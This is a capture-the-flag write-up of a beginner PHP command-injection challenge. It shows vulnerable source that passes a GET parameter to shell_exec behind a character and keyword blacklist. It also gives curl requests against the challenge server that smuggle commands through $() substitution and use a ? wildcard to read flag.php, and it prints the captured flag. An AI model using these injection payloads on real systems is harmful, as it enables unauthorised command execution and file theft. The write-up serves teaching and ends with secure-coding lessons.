# OWASP Level 0x10 – Command Injection Filter Bypass

**Category:** Web
**Vulnerability:** OS Command Injection – Filter Bypass
**CWE:** CWE-78 – Improper Neutralization of Special Elements used in an OS Command
**Difficulty:** Beginner

## 1. Overview

The challenge asks us to enter the name of a file whose permissions we want to check.

The application uses the Linux `ls -la` command and accepts user input through the GET parameter `pass`.

Unlike the previous challenge, this one introduces filters to prevent command injection.

## 2. Analysing the Source Code

Clicking **View Source** revealed the following PHP code:

```php
<?php
    if(!empty($_GET["pass"])){
        $text=htmlentities($_GET["pass"]);
        if (!preg_match("[;|&|`|\||\*]",$text)){
            if(!preg_match("/flag/i",$text)){
                $output=htmlentities(shell_exec("ls -la $text 2>&1"));
                echo $output;
            }
            else{
                echo "Oops! I'm sorry to tell you. You can't read the flag :)";
            }
        }
        else{
            echo "Do not Hack Me!";
        }
    }
?>
```

There are two filters:

1. The first filter attempts to block special characters such as `;`, `|`, `&`, backticks and `*`.
2. The second filter blocks the word `flag`, regardless of capitalization.

However, the application still directly inserts user input into:

```php
shell_exec("ls -la $text 2>&1");
```

This leaves the application vulnerable to command injection.

## 3. Exploring the Application

I first submitted:

```bash
curl -sG "http://51.20.129.205:5016/" --data-urlencode 'pass=.'
```

The application displayed the directory listing, revealing:

- `index.php`
- `index.css`
- `source.txt`
- `flag.php`

I also tested a semicolon:

```bash
curl -sG "http://51.20.129.205:5016/" --data-urlencode 'pass=;'
```

This time, the application responded:

```text
Do not Hack Me!
```

This confirmed that the special-character filter was blocking the semicolon.

## 4. Discovering Command Substitution

Since semicolons were blocked, I tried using shell command substitution with `$()`.

I submitted:

```bash
curl -sG "http://51.20.129.205:5016/" --data-urlencode 'pass=$(id)'
```

The response contained errors similar to:

```text
ls: cannot access 'uid=33(www-data)': No such file or directory
ls: cannot access 'gid=33(www-data)': No such file or directory
```

This was an important clue.

The shell had executed `id` and substituted its output into the original `ls` command.

This confirmed that command substitution was possible even though the application blocked several common shell metacharacters.

I then tested:

```bash
curl -sG "http://51.20.129.205:5016/" --data-urlencode 'pass=$(pwd)'
```

The directory listing appeared again, confirming that command substitution was working.

## 5. Bypassing the Flag Filter

The remaining problem was that the application explicitly blocked the word `flag`.

To bypass this restriction, I used the `?` wildcard.

In shell wildcard matching:

- `*` matches zero or more characters.
- `?` matches exactly one character.

Therefore:

```text
f?ag.php
```

matches:

```text
flag.php
```

The advantage is that our input does not contain the literal substring `flag`.

## 6. Retrieving the Flag

I used the following command:

```bash
curl -sG "http://51.20.129.205:5016/" --data-urlencode 'pass=$(cat f?ag.php)'
```

The shell executed `cat f?ag.php`, resolved the wildcard to `flag.php`, and substituted the file contents into the original command.

The response revealed the flag.

## 7. Flag

```text
oswap{f8de0f1ef78835426d385003b6e59182}
```

## 8. Vulnerability Explanation

This challenge demonstrates **OS Command Injection with a blacklist filter bypass**.

The application attempted to prevent command injection by blocking selected special characters and the word `flag`.

However, it overlooked shell command substitution using `$()` and wildcard matching using `?`.

The injected command was:

```bash
$(cat f?ag.php)
```

This allowed us to execute a command and access the protected file without using the explicitly blocked characters or keyword.

## 9. Key Takeaways

- Never directly concatenate user input into shell commands.
- Blacklist-based filtering is unreliable because shells support many alternative syntaxes.
- `$()` performs command substitution.
- `?` matches exactly one character in shell wildcard expansion.
- `htmlentities()` is designed for HTML output encoding, not shell command protection.
- Avoid shell execution when a language-native function can perform the required operation.
